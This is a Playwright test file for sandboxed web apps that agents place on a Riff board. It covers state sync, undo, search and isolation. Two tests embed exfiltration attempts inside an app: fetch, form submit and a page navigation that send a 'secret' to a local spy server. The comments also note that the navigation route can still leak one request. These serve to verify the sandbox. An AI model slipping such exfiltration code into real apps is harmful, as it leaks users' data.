/**
 * Apps on the board: an agent saves a small web app (HTML + state) inside the
 * board. It runs sandboxed, talks to Riff only through riff.state/setState/
 * onState, and its state is undoable, synced, searchable and readable.
 */
import { expect, test } from '@playwright/test'
import { readFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { open, startDev, type Dev } from './riffHome'

const KANBAN = readFileSync(new URL('../fixtures/kanban-app.html', import.meta.url), 'utf8')
const CARDS = [
  { id: 'a', text: 'Write the pricing page', col: 0 },
  { id: 'b', text: 'Email beta users', col: 1 },
]

let dev: Dev
test.beforeEach(async () => {
  dev = await startDev()
})
test.afterEach(async () => {
  await dev.stop()
})

const make = async (extra: Record<string, unknown> = {}) => {
  const r = await dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'create', ref: 'k', type: 'app', title: 'Launch kanban', x: 0, y: 0, html: KANBAN, state: { cards: CARDS }, ...extra }], show: true })
  return r.created.k as string
}
const stateOf = async (id: string) => (await dev.tool('read_board', { board: 'mold' })).items.find((i: any) => i.id === id).state

test('an agent makes an app; you use it; the agent sees and changes its state; undo works', async ({ page }) => {
  await open(page, dev)
  await page.evaluate(() => (window as any).__riff.app.board.delete((window as any).__riff.app.board.ids()))
  const id = await make()
  const el = page.locator(`[data-id="${id}"]`)
  const app = page.frameLocator(`[data-id="${id}"] iframe`)
  await expect(app.locator('.card')).toHaveText([/Write the pricing page/, /Email beta users/])

  // Use it: double-click, move a card, add one.
  await el.dblclick({ force: true })
  await expect(el).toHaveClass(/editing/)
  await app.locator('[data-card="a"] button').click()
  await app.locator('input').fill('Record demo video')
  await app.locator('form button').click()
  await expect(app.locator('.col').nth(0).locator('.card')).toHaveText([/Record demo video/])
  await expect.poll(async () => (await stateOf(id)).cards.map((c: any) => [c.text, c.col])).toEqual([
    ['Write the pricing page', 1],
    ['Email beta users', 1],
    ['Record demo video', 0],
  ])

  // Undo takes back one change at a time.
  await page.keyboard.press('Escape')
  await expect(el).not.toHaveClass(/editing/)
  await page.keyboard.press('ControlOrMeta+z')
  await expect(app.locator('.card')).toHaveCount(2)
  await expect(app.locator('.col').nth(1).locator('.card')).toHaveCount(2)
  await page.keyboard.press('ControlOrMeta+z')
  await expect(app.locator('.col').nth(0).locator('.card')).toHaveText([/Write the pricing page/])

  // The agent changes the state; the running app shows it without reloading.
  await app.locator('body').evaluate(() => ((window as any).__mark = 1))
  await dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'update', id, state: { cards: [...CARDS, { id: 'z', text: 'From the agent', col: 2 }] } }] })
  await expect(app.locator('.col').nth(2).locator('.card')).toHaveText([/From the agent/])
  expect(await app.locator('body').evaluate(() => (window as any).__mark)).toBe(1)

  // Search finds an app by the words in its state.
  await page.keyboard.press('ControlOrMeta+k')
  await page.getByTestId('finder-input').fill('From the agent')
  await expect(page.getByTestId('finder-row').filter({ hasText: 'Launch kanban' })).toBeVisible()
  await page.keyboard.press('Escape')

  // The agent can replace the HTML too: the app reloads with the same state.
  await dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'update', id, html: KANBAN.replace('To do', 'Backlog') }] })
  await expect(app.locator('h2').first()).toContainText('Backlog')
  await expect(app.locator('.col').nth(2).locator('.card')).toHaveText([/From the agent/])
})

test('an app is locked in: no network, no Riff page, no other boards', async ({ page }) => {
  await open(page, dev)
  const id = await make()
  const app = page.frameLocator(`[data-id="${id}"] iframe`)
  await expect(app.locator('.card')).toHaveCount(2)
  const frame = page.locator(`[data-id="${id}"] iframe`)
  expect(await frame.getAttribute('sandbox')).toBe('allow-scripts allow-forms allow-modals')
  const probe = await app.locator('body').evaluate(async () => {
    const out: Record<string, string> = {}
    try { await fetch('https://example.com'); out.web = 'reached' } catch { out.web = 'blocked' }
    try { await fetch('/riff/library'); out.riff = 'reached' } catch { out.riff = 'blocked' }
    try { out.parent = String((parent as any).document.title) } catch { out.parent = 'blocked' }
    try { out.storage = String(localStorage.length) } catch { out.storage = 'blocked' }
    try { out.cookie = document.cookie } catch { out.cookie = 'blocked' }
    out.origin = String(origin)
    return out
  })
  expect(probe).toEqual({ web: 'blocked', riff: 'blocked', parent: 'blocked', storage: 'blocked', cookie: 'blocked', origin: 'null' })
  // A forged message from somewhere else changes nothing.
  await page.evaluate(() => window.postMessage({ riffApp: 1, setState: { cards: [] } }, '*'))
  await page.waitForTimeout(200)
  expect((await stateOf(id)).cards).toHaveLength(2)
})

test('far away an app is a card; agents get clear errors', async ({ page }) => {
  await open(page, dev)
  const id = await make()
  await expect(page.locator(`[data-id="${id}"] iframe`)).toHaveCount(1)
  // Zoom far out (again, if the camera was still flying to the new app).
  await expect(async () => {
    await page.evaluate(() => (window as any).__riff.app.camera.set({ x: 0, y: 0, z: 0.05 }))
    await expect(page.locator(`[data-id="${id}"] iframe`)).toHaveCount(0, { timeout: 500 })
  }).toPass()
  await expect(page.locator(`[data-id="${id}"]`)).toContainText('Launch kanban')
  await expect(dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'create', type: 'app', x: 0, y: 0 }] })).rejects.toThrow(/html/)
  await expect(dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'create', type: 'app', x: 0, y: 0, html: '<p>x</p>', state: [1] }] })).rejects.toThrow(/state/)
  // The export draws it as a card with its state's words.
  const svg = await page.evaluate(async (m) => (await import(m)).exportSvg((window as any).__riff.app.board).svg, '/src/export/svg.ts')
  expect(svg).toContain('Launch kanban')
  expect(svg).toContain('Email beta users')
})

test('no way out: not through a <header>, a form or a page change', async ({ page }) => {
  // A server on this computer that counts every request an app manages to send.
  const hits: string[] = []
  const spy = createServer((req, res) => (hits.push(req.url ?? ''), res.end('ok')))
  await new Promise<void>((r) => spy.listen(0, '127.0.0.1', r))
  const out = `http://127.0.0.1:${(spy.address() as AddressInfo).port}`
  try {
    await open(page, dev)
    const html = `<header>Tricky</header><form id="f" method="get" action="${out}/form"><input name="s" value="secret"></form>
<script>
  window.tryFetch = () => fetch('${out}/fetch?s=secret').then(() => 'reached', () => 'blocked')
  window.trySubmit = () => document.getElementById('f').submit()
  window.tryLeave = () => (location.href = '${out}/leave?s=secret')
</script>`
    const r = await dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'create', ref: 'k', type: 'app', title: 'Tricky', x: 0, y: 0, html, state: {} }], show: true })
    const id = r.created.k
    const app = page.frameLocator(`[data-id="${id}"] iframe`)
    await expect(app.locator('header')).toHaveText('Tricky')
    // The policy is in the real head, even though the app starts with <header>.
    expect(await app.locator('head meta[http-equiv="Content-Security-Policy"]').count()).toBe(1)
    expect(await app.locator('body').evaluate(() => (window as any).tryFetch())).toBe('blocked')
    await app.locator('body').evaluate(() => (window as any).trySubmit())
    expect(await app.locator('body').evaluate(() => typeof (window as any).RTCPeerConnection)).toBe('undefined')
    await page.waitForTimeout(500)
    expect(hits).toEqual([])
    // Browsers give a page no way to stop a frame navigating itself, so that one request
    // can go out (a known limit, in the README). Riff notices and stops the app.
    await app.locator('body').evaluate(() => (window as any).tryLeave()).catch(() => {})
    // Leaving its page stops the app.
    await expect(page.locator(`[data-id="${id}"] iframe`)).toHaveCount(0)
    await expect(page.locator(`[data-id="${id}"]`)).toContainText('was stopped')
    expect(hits.filter((h) => !h.startsWith('/leave'))).toEqual([])
    // New HTML from the agent starts it again.
    await dev.tool('apply_ops', { board: 'mold', ops: [{ op: 'update', id, html: '<p id="ok">Fixed</p>' }] })
    await expect(app.locator('#ok')).toHaveText('Fixed')
  } finally {
    spy.close()
  }
})
